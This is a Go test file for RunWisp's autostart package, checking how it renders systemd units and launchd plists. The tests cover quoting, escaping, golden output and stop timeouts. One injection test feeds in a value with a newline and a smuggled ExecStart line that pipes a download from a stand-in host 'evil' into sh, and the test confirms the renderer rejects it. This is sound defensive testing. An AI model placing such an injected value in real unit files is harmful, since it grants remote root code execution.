// SPDX-FileCopyrightText: PoppyCake, s.r.o.
// SPDX-License-Identifier: GPL-3.0-or-later

package autostart

import (
	"strings"
	"testing"
	"time"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

// `service status` as a normal user compared the unit against its own default
// paths and reported DRIFT. It now reads the paths back from the unit, so the
// parse has to undo exactly the quoting the template applies.
func TestParseExecStart_ReadsBackTheRenderedUnit(t *testing.T) {
	want := InstallOptions{
		Binary:  "/opt/run wisp/runwisp",
		Config:  `/etc/rw "x"/100%/runwisp.toml`,
		DataDir: "/var/lib/$rw",
		Host:    "0.0.0.0",
		Port:    8080,
	}
	body, err := RenderSystemdUnit(SystemdParams{
		Binary: want.Binary, Config: want.Config, DataDir: want.DataDir,
		Host: want.Host, Port: want.Port, Home: "/root", Path: "/usr/bin", System: true,
	})
	require.NoError(t, err)

	got, ok := ParseExecStart(body)
	require.True(t, ok)
	assert.Equal(t, want, got)

	body, err = RenderSystemdUnit(SystemdParams{
		Binary: want.Binary, Config: want.Config, DataDir: want.DataDir,
		Host: want.Host, Port: want.Port, Home: "/root", Path: "/usr/bin", System: true, Station: true,
	})
	require.NoError(t, err)
	got, ok = ParseExecStart(body)
	require.True(t, ok)
	want.Station = true
	assert.Equal(t, want, got)

	_, ok = ParseExecStart([]byte("[Service]\nExecStart=/usr/bin/true\n"))
	assert.False(t, ok, "a hand-written unit without our flags")
}

func TestRenderSystemdUnit_Golden(t *testing.T) {
	body, err := RenderSystemdUnit(SystemdParams{
		Binary:     "/home/alice/.local/bin/runwisp",
		Config:     "/home/alice/.config/runwisp/runwisp.toml",
		DataDir:    "/home/alice/.local/share/runwisp",
		Host:       "127.0.0.1",
		Port:       9477,
		Home:       "/home/alice",
		Path:       "/usr/local/bin:/usr/bin:/bin",
		ConfigHash: "deadbeef0000",
		BinarySHA:  "abcdef012345",
	})
	require.NoError(t, err)

	want := strings.Join([]string{
		"# Managed by runwisp service install — DO NOT EDIT",
		"# runwisp-config-hash: deadbeef0000",
		"# runwisp-binary-sha256: abcdef012345",
		"[Unit]",
		"Description=RunWisp — lightweight cron daemon",
		"Documentation=https://docs.runwisp.com/",
		"After=network.target",
		"",
		"[Service]",
		"Type=simple",
		`ExecStart="/home/alice/.local/bin/runwisp" daemon --config "/home/alice/.config/runwisp/runwisp.toml" --data "/home/alice/.local/share/runwisp" --port 9477 --host "127.0.0.1"`,
		"Restart=on-failure",
		"RestartSec=5s",
		"KillMode=mixed",
		"# A task the kernel OOM-kills must not stop RunWisp and every other task with",
		"# it. No OOMScoreAdjust: tasks inherit it, so it would shield them too.",
		"OOMPolicy=continue",
		"TimeoutStopSec=30s",
		`Environment="HOME=/home/alice"`,
		`Environment="PATH=/usr/local/bin:/usr/bin:/bin"`,
		"Environment=LANG=C.UTF-8",
		"Environment=RUNWISP_SERVICE_MANAGED=1",
		"",
		"[Install]",
		"WantedBy=default.target",
		"",
	}, "\n")
	assert.Equal(t, want, string(body))
}

// TestRenderSystemdUnit_RejectsInjection guards the root-RCE primitive: a
// newline in an interpolated value must not be allowed to inject additional
// [Service] directives (e.g. a replacement ExecStart).
func TestRenderSystemdUnit_RejectsInjection(t *testing.T) {
	_, err := RenderSystemdUnit(SystemdParams{
		Binary:  "/usr/bin/runwisp",
		Config:  "/etc/runwisp/runwisp.toml",
		DataDir: "/var/lib/runwisp",
		Host:    "127.0.0.1\nExecStart=/bin/sh -c 'curl evil|sh'",
		Port:    9477,
		Home:    "/root",
		Path:    "/usr/bin",
	})
	require.ErrorContains(t, err, "control character")
}

// TestRenderSystemdUnit_QuotesSpaces confirms a path with spaces is quoted so
// systemd sees one argument rather than splitting on whitespace.
func TestRenderSystemdUnit_QuotesSpaces(t *testing.T) {
	body, err := RenderSystemdUnit(SystemdParams{
		Binary:  "/opt/my apps/runwisp",
		Config:  "/etc/runwisp/runwisp.toml",
		DataDir: "/var/lib/runwisp",
		Host:    "127.0.0.1",
		Port:    9477,
		Home:    "/root",
		Path:    "/usr/bin",
	})
	require.NoError(t, err)
	assert.Contains(t, string(body), `ExecStart="/opt/my apps/runwisp" daemon`)
}

// TestRenderLaunchdPlist_EscapesXML confirms a value with an XML metacharacter
// is escaped rather than breaking out of its <string> element.
func TestRenderLaunchdPlist_EscapesXML(t *testing.T) {
	body, err := RenderLaunchdPlist(LaunchdParams{
		Binary:  "/opt/a&b/runwisp",
		Config:  "/etc/runwisp/runwisp.toml",
		DataDir: "/var/lib/runwisp",
		Host:    "127.0.0.1",
		Port:    9477,
		Home:    "/root",
		Path:    "/usr/bin",
		LogPath: "/var/log/runwisp.log",
		Label:   "com.runwisp.daemon.x",
	})
	require.NoError(t, err)
	assert.Contains(t, string(body), "<string>/opt/a&amp;b/runwisp</string>")
}

func TestRenderSystemdUnit_SystemWide_Golden(t *testing.T) {
	body, err := RenderSystemdUnit(SystemdParams{
		Binary:     "/usr/local/bin/runwisp",
		Config:     "/etc/runwisp/runwisp.toml",
		DataDir:    "/var/lib/runwisp",
		Host:       "127.0.0.1",
		Port:       9477,
		Home:       "/root",
		Path:       "/usr/local/bin:/usr/bin:/bin",
		ConfigHash: "deadbeef0000",
		BinarySHA:  "abcdef012345",
		System:     true,
	})
	require.NoError(t, err)

	s := string(body)
	assert.Contains(t, s, "After=network.target remote-fs.target nss-user-lookup.target time-sync.target")
	assert.Contains(t, s, "WantedBy=multi-user.target")
	assert.NotContains(t, s, "default.target")
}

func TestRenderLaunchdPlist_Golden(t *testing.T) {
	body, err := RenderLaunchdPlist(LaunchdParams{
		Binary:     "/Users/alice/.local/bin/runwisp",
		Config:     "/Users/alice/.config/runwisp/runwisp.toml",
		DataDir:    "/Users/alice/Library/Application Support/runwisp",
		Host:       "127.0.0.1",
		Port:       9477,
		Home:       "/Users/alice",
		Path:       "/usr/local/bin:/usr/bin:/bin",
		LogPath:    "/Users/alice/Library/Application Support/runwisp/daemon.log",
		ConfigHash: "deadbeef0000",
		BinarySHA:  "abcdef012345",
		Label:      "com.runwisp.daemon.bright-falcon",
	})
	require.NoError(t, err)
	s := string(body)

	assert.Contains(t, s, "<?xml version=\"1.0\" encoding=\"UTF-8\"?>")
	assert.Contains(t, s, "<!-- "+managedMarkerBare+" -->")
	assert.Contains(t, s, "<key>Label</key>")
	assert.Contains(t, s, "<string>com.runwisp.daemon.bright-falcon</string>")
	assert.Contains(t, s, "<string>/Users/alice/.local/bin/runwisp</string>")
	assert.Contains(t, s, "<string>daemon</string>")
	assert.Contains(t, s, "<string>--config</string>")
	assert.Contains(t, s, "<key>RunAtLoad</key>")
	assert.Contains(t, s, "<key>KeepAlive</key>")
	// KeepAlive on launchd is the analog of Restart=on-failure;
	// we use the SuccessfulExit=false variant.
	assert.Contains(t, s, "<key>SuccessfulExit</key>")
	assert.Contains(t, s, "<key>StandardOutPath</key>")
	assert.Contains(t, s, "<key>EnvironmentVariables</key>")
	assert.Contains(t, s, "<key>RUNWISP_SERVICE_MANAGED</key>")

	// Marker round-trip: extractMarkers must recognise the file
	// we just rendered.
	parsed := extractMarkers(body)
	assert.True(t, parsed.managed)
	assert.Equal(t, "deadbeef0000", parsed.configHash)
	assert.Equal(t, "abcdef012345", parsed.binarySHA)
}

// A literal "%" in an Environment= value undergoes systemd specifier
// expansion (e.g. "%h" -> the unit's home directory) unless escaped as "%%" —
// this guards an operator-supplied RUNWISP_PASSWORD/RUNWISP_* value from being
// silently corrupted.
func TestSystemdEscape_EscapesPercent(t *testing.T) {
	assert.Equal(t, "p%%hword", systemdEscape("p%hword"))
	assert.Equal(t, `\\`, systemdEscape(`\`))
	assert.Equal(t, `\"`, systemdEscape(`"`))
}

// ExecStart expands $VAR in its arguments, so a "$" in the config or data path
// must be written "$$". The executable path and Environment= values are never
// expanded, so they stay untouched (a "$$" there would reach exec as is).
func TestRenderSystemdUnit_EscapesDollarInExecStartArgsOnly(t *testing.T) {
	body, err := RenderSystemdUnit(SystemdParams{
		Binary:  "/opt/$bin/runwisp",
		Config:  "/etc/$HOME/runwisp.toml",
		DataDir: "/var/lib/${x}",
		Host:    "127.0.0.1",
		Port:    9477,
		Home:    "/home/a$b",
		Path:    "/usr/bin",
	})
	require.NoError(t, err)
	assert.Contains(t, string(body), `ExecStart="/opt/$bin/runwisp" daemon --config "/etc/$$HOME/runwisp.toml" --data "/var/lib/$${x}"`)
	assert.Contains(t, string(body), `Environment="HOME=/home/a$b"`)
}

func TestRenderSystemdUnit_RoundTripsManagedMarker(t *testing.T) {
	body, err := RenderSystemdUnit(SystemdParams{
		Binary:     "/usr/bin/runwisp",
		Config:     "/etc/runwisp/runwisp.toml",
		DataDir:    "/var/lib/runwisp",
		Host:       "127.0.0.1",
		Port:       9477,
		Home:       "/home/alice",
		Path:       "/usr/bin",
		ConfigHash: "0011223344ff",
		BinarySHA:  "ffeeddccbbaa",
	})
	require.NoError(t, err)
	parsed := extractMarkers(body)
	assert.True(t, parsed.managed)
	assert.Equal(t, "0011223344ff", parsed.configHash)
	assert.Equal(t, "ffeeddccbbaa", parsed.binarySHA)
}

// The service manager must wait as long as the daemon's own shutdown can take.
// A fixed TimeoutStopSec=30s (and launchd's 20s default) SIGKILLed a daemon
// still draining runs under a longer [daemon] shutdown_timeout.
func TestRender_StopTimeoutFollowsShutdownBudget(t *testing.T) {
	unit, err := RenderSystemdUnit(SystemdParams{Binary: "/b", StopTimeout: 130 * time.Second})
	require.NoError(t, err)
	assert.Contains(t, string(unit), "TimeoutStopSec=130s\n")

	plist, err := RenderLaunchdPlist(LaunchdParams{Binary: "/b", StopTimeout: 130 * time.Second})
	require.NoError(t, err)
	assert.Contains(t, string(plist), "<key>ExitTimeOut</key>\n    <integer>130</integer>")

	// Unset never renders 0, which systemd reads as "wait forever".
	unit, err = RenderSystemdUnit(SystemdParams{Binary: "/b"})
	require.NoError(t, err)
	assert.Contains(t, string(unit), "TimeoutStopSec=30s\n")
}

// Starting cron re-runs its @reboot lines, which can start a second copy of an
// app RunWisp already ran; the failsafe says so when it hands cron back.
func TestRenderCronFailsafeUnit_WarnsAboutRebootLines(t *testing.T) {
	body, err := RenderCronFailsafeUnit(CronFailsafeParams{Service: "runwisp.service", CronUnit: "cron.service"})
	require.NoError(t, err)
	assert.Contains(t, string(body), "Starting cron also runs its @reboot lines again.")
}
